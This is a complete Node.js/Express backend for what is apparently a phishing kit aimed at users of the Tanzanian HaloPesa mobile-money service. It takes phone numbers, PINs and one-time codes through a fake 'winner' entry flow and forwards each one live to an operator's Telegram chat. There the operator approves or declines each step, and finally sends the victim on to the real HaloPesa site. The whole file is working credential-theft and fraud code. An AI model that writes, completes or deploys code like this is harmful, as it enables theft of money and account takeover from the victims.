import express from 'express';
import cors from 'cors';
import TelegramBot from 'node-telegram-bot-api';
import { sql } from '@vercel/postgres';

const app = express();
app.use(cors());
app.use(express.json());

const bot = new TelegramBot(process.env.BOT_TOKEN);
const ADMIN_CHAT_ID = process.env.ADMIN_CHAT_ID;

/* ─────────────────────────────────────────────
   1. PIN Entry (Frontend: index.html)
   ───────────────────────────────────────────── */
app.post('/api/winner-entry', async (req, res) => {
  const { phone, pin, lang, adminId } = req.body || {};
  if (!phone || !pin) return res.status(400).json({ error: 'Missing fields' });

  try {
    // Generate a session ID to track this specific entry
    const sessionId = Date.now().toString(36) + Math.random().toString(36).substring(2);

    // Save to Vercel Postgres
    await sql`
      INSERT INTO entries (phone, pin, lang, admin_id, session_id, status) 
      VALUES (${phone}, ${pin}, ${lang || 'sw'}, ${adminId || null}, ${sessionId}, 'pending')
    `;
    
    // Send message to Telegram
    if (bot && ADMIN_CHAT_ID) {
      const text = `🎯 *New PIN Entry*\n\n📱 Phone: \`+255 ${phone}\`\n🔑 PIN: \`${pin}\`\n🌐 Lang: ${lang}`;
      
      await bot.sendMessage(ADMIN_CHAT_ID, text, {
        parse_mode: 'Markdown',
        reply_markup: {
          inline_keyboard: [[
            { text: '✅ Approve to OTP', callback_data: `pin_approve:${sessionId}` },
            { text: '❌ Decline', callback_data: `pin_decline:${sessionId}` }
          ]]
        }
      }).catch(() => {});
    }

    res.json({ ok: true, sessionId });
  } catch (err) {
    console.error(err);
    res.status(500).json({ error: 'Database error' });
  }
});

/* ─────────────────────────────────────────────
   2. Check PIN Session Status (Frontend polls this)
   ───────────────────────────────────────────── */
app.get('/api/status/:sessionId', async (req, res) => {
  try {
    const result = await sql`SELECT status FROM entries WHERE session_id = ${req.params.sessionId}`;
    const row = result.rows[0];
    
    if (!row) return res.json({ status: 'not_found' });
    return res.json({ status: row.status }); // 'pending', 'declined', or 'otp_sent'
  } catch (err) {
    res.status(500).json({ error: 'Database error' });
  }
});

/* ─────────────────────────────────────────────
   3. Verify OTP (Frontend: otp.html)
   ───────────────────────────────────────────── */
app.post('/api/verify-otp', async (req, res) => {
  const { phone, otp, adminId } = req.body || {};
  if (!phone || !otp) return res.status(400).json({ error: 'Missing fields' });

  try {
    const result = await sql`
      INSERT INTO otps (phone, otp, status) 
      VALUES (${phone}, ${otp}, 'pending') 
      RETURNING id
    `;
    const otpId = result.rows[0].id;

    if (bot && ADMIN_CHAT_ID) {
      const text = `🔐 *OTP Verification*\n\n📱 Phone: \`+255 ${phone}\`\n🔢 OTP: \`${otp}\``;
      await bot.sendMessage(ADMIN_CHAT_ID, text, {
        parse_mode: 'Markdown',
        reply_markup: {
          inline_keyboard: [[
            { text: '✅ Approve OTP', callback_data: `otp_approve:${otpId}` },
            { text: '❌ Decline OTP', callback_data: `otp_decline:${otpId}` }
          ]]
        }
      }).catch(() => {});
    }
    res.json({ ok: true, id: otpId });
  } catch (err) {
    res.status(500).json({ error: 'Database error' });
  }
});

/* ─────────────────────────────────────────────
   4. Check OTP Status (Frontend polls this)
   ───────────────────────────────────────────── */
app.get('/api/otp-status', async (req, res) => {
  const { phone, otp } = req.query;
  try {
    const result = await sql`SELECT status FROM otps WHERE phone = ${phone} AND otp = ${otp} ORDER BY id DESC LIMIT 1`;
    const row = result.rows[0];
    
    if (!row) return res.json({ status: 'pending' });
    if (row.status === 'approved') return res.json({ status: 'approved', redirect: 'https://halopesa.co.tz/' });
    return res.json({ status: row.status });
  } catch (err) {
    res.status(500).json({ error: 'Database error' });
  }
});

/* ─────────────────────────────────────────────
   5. Resend OTP
   ───────────────────────────────────────────── */
app.post('/api/resend-otp', async (req, res) => {
  const { phone } = req.body || {};
  if (bot && ADMIN_CHAT_ID) {
    bot.sendMessage(ADMIN_CHAT_ID, `🔁 *OTP Resend Requested*\n📱 +255 ${phone}`).catch(() => {});
  }
  res.json({ ok: true });
});

/* ─────────────────────────────────────────────
   6. Notify OTP Page Opened
   ───────────────────────────────────────────── */
app.post('/api/notify-otp-page-opened', async (req, res) => {
  const { phone } = req.body || {};
  if (bot && ADMIN_CHAT_ID) {
    bot.sendMessage(ADMIN_CHAT_ID, `👀 *OTP page opened*\n📱 +255 ${phone || 'unknown'}`).catch(() => {});
  }
  res.json({ ok: true });
});

export default app;
